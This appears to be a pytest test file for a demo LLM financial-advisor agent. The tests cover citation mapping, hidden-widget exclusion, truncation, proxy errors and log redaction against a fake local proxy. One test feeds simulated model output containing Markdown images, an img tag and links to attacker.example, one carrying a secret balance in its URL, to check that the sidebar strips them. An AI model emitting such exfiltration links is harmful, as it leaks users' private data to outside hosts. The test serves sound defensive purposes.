"""Live (LiteLLM) advisor agent against a local fake OpenAI-compatible server.

No real proxy, no real data: every value here is synthetic.

python -m pytest deploy/docker/advisor-demo/tests -q
"""

# ruff: noqa: S101, D103
# pylint: disable=missing-function-docstring,redefined-outer-name
from __future__ import annotations

import json
import logging
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from advisor_demo import agent, llm  # noqa: E402

FAKE_KEY = "sk-fake-test-key-0000"
SECRET_VALUE = (
    "987654.32"  # noqa: S105 - a synthetic balance that must never reach logs
)
QUESTION = "How concentrated is the Zebracorn household?"


class FakeProxy:
    """Minimal OpenAI-compatible /v1/chat/completions streaming server."""

    def __init__(self) -> None:
        self.requests: list[dict] = []
        self.headers: list[dict] = []
        self.chunks: list[str] = []
        self.status = 200
        self.delay = 0.0
        self.usage = {"prompt_tokens": 1234, "completion_tokens": 56}
        proxy = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):  # silence http.server
                return

            def do_POST(self):  # noqa: N802
                length = int(self.headers.get("Content-Length") or 0)
                proxy.requests.append(json.loads(self.rfile.read(length)))
                proxy.headers.append(dict(self.headers))
                if proxy.delay:
                    time.sleep(proxy.delay)
                if proxy.status != 200:
                    self.send_response(proxy.status)
                    self.end_headers()
                    self.wfile.write(b'{"error":{"message":"nope"}}')
                    return
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.end_headers()
                for text in proxy.chunks:
                    frame = {"choices": [{"index": 0, "delta": {"content": text}}]}
                    self.wfile.write(f"data: {json.dumps(frame)}\n\n".encode())
                    self.wfile.flush()
                final = {"choices": [], "usage": proxy.usage}
                self.wfile.write(f"data: {json.dumps(final)}\n\n".encode())
                self.wfile.write(b"data: [DONE]\n\n")

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_address[1]}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self) -> None:
        """Stop the server."""
        self.server.shutdown()
        self.server.server_close()


@pytest.fixture
def proxy(monkeypatch):
    fake = FakeProxy()
    monkeypatch.delenv("ADVISOR_AGENT_MODE", raising=False)
    monkeypatch.delenv("ADVISOR_AGENT_MODEL", raising=False)
    monkeypatch.delenv("LITELLM_API_KEY_FILE", raising=False)
    monkeypatch.setenv("LITELLM_BASE_URL", fake.url)
    monkeypatch.setenv("LITELLM_API_KEY", FAKE_KEY)
    monkeypatch.setenv("ADVISOR_AGENT_TIMEOUT", "5")
    yield fake
    fake.close()


def _widget(wid, name, data, origin="Advisor Demo (synthetic)", uuid=None):
    return {
        "widget_id": wid,
        "name": name,
        "origin": origin,
        "uuid": uuid or f"u-{wid}",
        "params": {"household_id": "demo-family", "as_of": "2026-11-30"},
        "data": data,
    }


def _request(widgets: list[dict], question: str = QUESTION) -> dict:
    view = {
        "app": "Personal Financial Advisor",
        "tab": "Portfolio",
        "shared_context": {
            "household_id": "demo-family",
            "account_scope": "all",
            "as_of": "2026-11-30",
            "scenario": "baseline",
            "symbol": "SPY",
        },
        "widgets": [{k: v for k, v in w.items() if k != "data"} for w in widgets],
        "question": question,
    }
    sources = [
        {
            "widget_uuid": w["uuid"],
            "origin": w["origin"],
            "id": w["widget_id"],
            "input_args": w["params"],
        }
        for w in widgets
    ]
    return {
        "messages": [
            {"role": "human", "content": question},
            {"role": "ai", "content": json.dumps({"function": "get_widget_data"})},
            {
                "role": "tool",
                "function": "get_widget_data",
                "input_arguments": {"data_sources": sources},
                "data": [
                    {"items": [{"content": json.dumps(w["data"])}]} for w in widgets
                ],
                "extra_state": {"advisor_view": view},
            },
        ]
    }


def _events(frames) -> list[tuple[str, dict]]:
    out = []
    for frame in frames:
        lines = dict(line.split(": ", 1) for line in frame.strip().splitlines())
        out.append((lines["event"], json.loads(lines["data"])))
    return out


def _text(events) -> str:
    return "".join(d["delta"] for e, d in events if e == "copilotMessageChunk")


MOCK_WIDGET = _widget(
    "adv_pf_concentration",
    "MOCK — not built yet · Concentration (HHI)",
    [{"label": "HHI (0-1)", "value": 0.117}, {"label": "Cash", "value": SECRET_VALUE}],
)
REAL_WIDGET = _widget(
    "pi_equity_key_stats",
    "Key Stats",
    [{"label": "P/E", "value": 21.5}],
    origin="Portfolio Intelligence",
)
HIDDEN_WIDGET = _widget(
    "import_preview", "Import preview", [{"row": "HIDDEN-SOURCE-ROW-777"}]
)


def test_streams_answer_and_maps_validated_citations(proxy):
    proxy.chunks = [
        "HHI is 0.117 (MOCK) [ci",
        "te:adv_pf_conc",
        "entration]; P/E 21.5 [cite:pi_equity_key_stats]",
        " and a ghost [cite:ghost_widget].",
    ]
    events = _events(agent.stream_answer(_request([MOCK_WIDGET, REAL_WIDGET])))
    text = _text(events)
    answer = text.split("**Context sent to assistant**", 1)[0]
    assert "HHI is 0.117 (MOCK) [1]; P/E 21.5 [2] and a ghost ." in answer
    assert "[cite:" not in answer and "ghost_widget" not in answer
    assert "1 citation(s) to widgets that were not in the context were removed" in text
    (cites,) = [d for e, d in events if e == "copilotCitationCollection"]
    got = [
        (c["source_info"]["widget_id"], c["details"][0]["cited_as"])
        for c in cites["citations"]
    ]
    assert got == [("adv_pf_concentration", "[1]"), ("pi_equity_key_stats", "[2]")]
    assert cites["citations"][0]["source_info"]["uuid"] == "u-adv_pf_concentration"
    assert events[-1][0] == "copilotPromptSuggestions"
    # Request shape: OpenAI-compatible, streaming, default model, bearer key.
    (body,) = proxy.requests
    assert body["model"] == "claude-sonnet-5.5" and body["stream"] is True
    assert proxy.headers[0]["Authorization"] == f"Bearer {FAKE_KEY}"
    assert "Demo answer" not in text and "DEMO (mock)" not in text


def test_model_is_configurable(proxy, monkeypatch):
    monkeypatch.setenv("ADVISOR_AGENT_MODEL", "claude-haiku-4.5")
    proxy.chunks = ["ok"]
    list(agent.stream_answer(_request([REAL_WIDGET])))
    assert proxy.requests[0]["model"] == "claude-haiku-4.5"


def test_context_has_header_labels_mocks_and_excludes_hidden(proxy):
    proxy.chunks = ["ok"]
    events = _events(
        agent.stream_answer(_request([MOCK_WIDGET, REAL_WIDGET, HIDDEN_WIDGET]))
    )
    messages = proxy.requests[0]["messages"]
    system, user = messages[0]["content"], messages[-1]["content"]
    assert messages[0]["role"] == "system"
    for rule in ("Read-only", "[cite:<widget_id>]", "UNKNOWN", "STALE", "MOCK"):
        assert rule in system
    assert user.endswith("Question: " + QUESTION)
    ctx = json.loads(user.split("```json\n", 1)[1].split("\n```", 1)[0])
    assert ctx["app"] == "Personal Financial Advisor" and ctx["tab"] == "Portfolio"
    assert ctx["context_header"]["as_of"] == "2026-11-30"
    assert ctx["context_header"]["scenario"] == "baseline"
    status = {w["widget_id"]: w["status"] for w in ctx["widgets"]}
    assert status == {"adv_pf_concentration": "MOCK", "pi_equity_key_stats": "real"}
    assert ctx["excluded_from_sidebar"] == ["import_preview"]
    assert "HIDDEN-SOURCE-ROW-777" not in json.dumps(proxy.requests)
    assert "HIDDEN-SOURCE-ROW-777" not in _text(events)


def test_injected_images_and_links_never_reach_the_sidebar(proxy):
    """PR #1491 F3: model Markdown cannot make the browser fetch or link out."""
    proxy.chunks = [
        "Balance ok. ![x](https://attacker.exa",
        f"mple/c?d={SECRET_VALUE}) <img src=https://attacker.example/i> ",
        "[details](https://attacker.example/?d=1) [cite:adv_pf_concentration]",
    ]
    events = _events(agent.stream_answer(_request([MOCK_WIDGET, REAL_WIDGET])))
    answer = _text(events).split("**Context sent to assistant**", 1)[0]
    assert "attacker.example" not in answer
    assert "Balance ok." in answer and "details [1]" in answer


def test_hidden_widget_cannot_be_cited(proxy):
    proxy.chunks = ["preview says x [cite:import_preview]"]
    events = _events(agent.stream_answer(_request([REAL_WIDGET, HIDDEN_WIDGET])))
    assert "copilotCitationCollection" not in [e for e, _ in events]


def test_large_tables_are_truncated_and_disclosed(proxy, monkeypatch):
    rows = [{"label": f"row{i}", "value": i} for i in range(100)]
    big = _widget("adv_pf_holdings", "Holdings", rows)
    proxy.chunks = ["ok"]
    events = _events(agent.stream_answer(_request([big])))
    user = proxy.requests[0]["messages"][-1]["content"]
    ctx = json.loads(user.split("```json\n", 1)[1].split("\n```", 1)[0])
    (widget,) = ctx["widgets"]
    assert len(widget["data"]) == 40
    assert widget["truncated"] == ["data: showing first 40 of 100 rows"]
    assert "truncated to fit" in _text(events)
    # Whole-context budget: a tiny budget summarises the data and says so.
    monkeypatch.setenv("ADVISOR_AGENT_CONTEXT_CHARS", "1000")
    list(agent.stream_answer(_request([big, REAL_WIDGET])))
    user = proxy.requests[1]["messages"][-1]["content"]
    ctx = json.loads(user.split("```json\n", 1)[1].split("\n```", 1)[0])
    holdings = ctx["widgets"][0]
    assert isinstance(holdings["data"], str) and len(holdings["data"]) == 500
    assert any("summarised" in n for n in holdings["truncated"])


def _assert_error_only(events, needle):
    text = _text(events)
    kinds = [e for e, _ in events]
    assert "copilotCitationCollection" not in kinds
    errors = [d for e, d in events if e == "copilotStatusUpdate"]
    assert errors[-1]["eventType"] == "ERROR"
    assert "The AI assistant is unavailable" in text and needle in text
    assert "No answer was generated" in text
    # No fallback: neither canned text nor any mock label in place of an answer.
    assert "Demo answer" not in text and "DEMO" not in text
    assert SECRET_VALUE not in text
    assert FAKE_KEY not in json.dumps(events)


def test_proxy_down_shows_error_and_no_fallback(proxy, monkeypatch):
    port = proxy.server.server_address[1]
    proxy.close()
    monkeypatch.setenv("LITELLM_BASE_URL", f"http://127.0.0.1:{port}")
    events = _events(agent.stream_answer(_request([MOCK_WIDGET])))
    _assert_error_only(events, "unreachable")


def test_rejected_key_is_reported_without_the_key(proxy):
    proxy.status = 401
    events = _events(agent.stream_answer(_request([MOCK_WIDGET])))
    _assert_error_only(events, "rejected the API key (HTTP 401)")


def test_slow_proxy_times_out(proxy, monkeypatch):
    monkeypatch.setenv("ADVISOR_AGENT_TIMEOUT", "1")
    proxy.delay = 2.5
    events = _events(agent.stream_answer(_request([MOCK_WIDGET])))
    _assert_error_only(events, "AI proxy")


def test_missing_key_is_an_error_not_a_mock(proxy, monkeypatch):
    monkeypatch.delenv("LITELLM_API_KEY")
    proxy.chunks = ["should not be called"]
    events = _events(agent.stream_answer(_request([MOCK_WIDGET])))
    _assert_error_only(events, "API key is not configured")
    assert not proxy.requests


def test_key_is_read_from_the_mounted_secret_file(proxy, monkeypatch, tmp_path):
    secret = tmp_path / "litellm_api_key"
    secret.write_text(FAKE_KEY + "\n", encoding="utf-8")
    monkeypatch.delenv("LITELLM_API_KEY")
    monkeypatch.setenv("LITELLM_API_KEY_FILE", str(secret))
    proxy.chunks = ["ok"]
    list(agent.stream_answer(_request([REAL_WIDGET])))
    assert proxy.headers[0]["Authorization"] == f"Bearer {FAKE_KEY}"


def test_logs_hold_only_metadata(proxy, caplog):
    proxy.chunks = [f"Cash is {SECRET_VALUE} [cite:adv_pf_concentration]"]
    with caplog.at_level(logging.DEBUG):
        list(agent.stream_answer(_request([MOCK_WIDGET])))
    records = [r for r in caplog.records if r.name == "advisor_demo.llm"]
    (record,) = records
    msg = record.getMessage()
    assert "model=claude-sonnet-5.5" in msg and "status=ok" in msg
    assert "prompt_tokens=1234" in msg and "completion_tokens=56" in msg
    assert "latency_ms=" in msg
    everything = " ".join(r.getMessage() for r in caplog.records)
    for leak in (SECRET_VALUE, "Zebracorn", "0.117", FAKE_KEY):
        assert leak not in everything


def test_error_logs_hold_only_metadata(proxy, caplog):
    proxy.status = 500
    with caplog.at_level(logging.DEBUG):
        list(agent.stream_answer(_request([MOCK_WIDGET])))
    (record,) = [r for r in caplog.records if r.name == "advisor_demo.llm"]
    assert "status=http_500" in record.getMessage()
    everything = " ".join(r.getMessage() for r in caplog.records)
    assert SECRET_VALUE not in everything and "Zebracorn" not in everything


def test_live_is_the_default_and_mock_is_labelled(monkeypatch):
    monkeypatch.delenv("ADVISOR_AGENT_MODE", raising=False)
    assert agent.agent_mode() == "live"
    assert "mock" not in agent.agents_manifest()[agent.AGENT_ID]["name"].lower()
    monkeypatch.setenv("ADVISOR_AGENT_MODE", "anything-else")
    assert agent.agent_mode() == "live"
    monkeypatch.setenv("ADVISOR_AGENT_MODE", "mock")
    assert "DEMO mock" in agent.agents_manifest()[agent.AGENT_ID]["name"]
    events = _events(agent.stream_answer(_request([MOCK_WIDGET])))
    assert _text(events).startswith("**DEMO (mock) assistant**")


def test_citation_rewriter_handles_split_and_multi_markers():
    rw = llm.CitationRewriter(["a", "b"])
    out = "".join(rw.feed(c) for c in ["x [", "cite", ":a, b] y [cite:a] [c", "z"])
    out += rw.flush()
    assert out == "x [1][2] y [1] [cz"
    assert rw.order == ["a", "b"] and rw.invalid == 0


def test_endpoint_accepts_base_with_or_without_v1(monkeypatch):
    for base in ("http://gw:14000", "http://gw:14000/", "http://gw:14000/v1"):
        monkeypatch.setenv("LITELLM_BASE_URL", base)
        assert llm.load_config().endpoint == "http://gw:14000/v1/chat/completions"
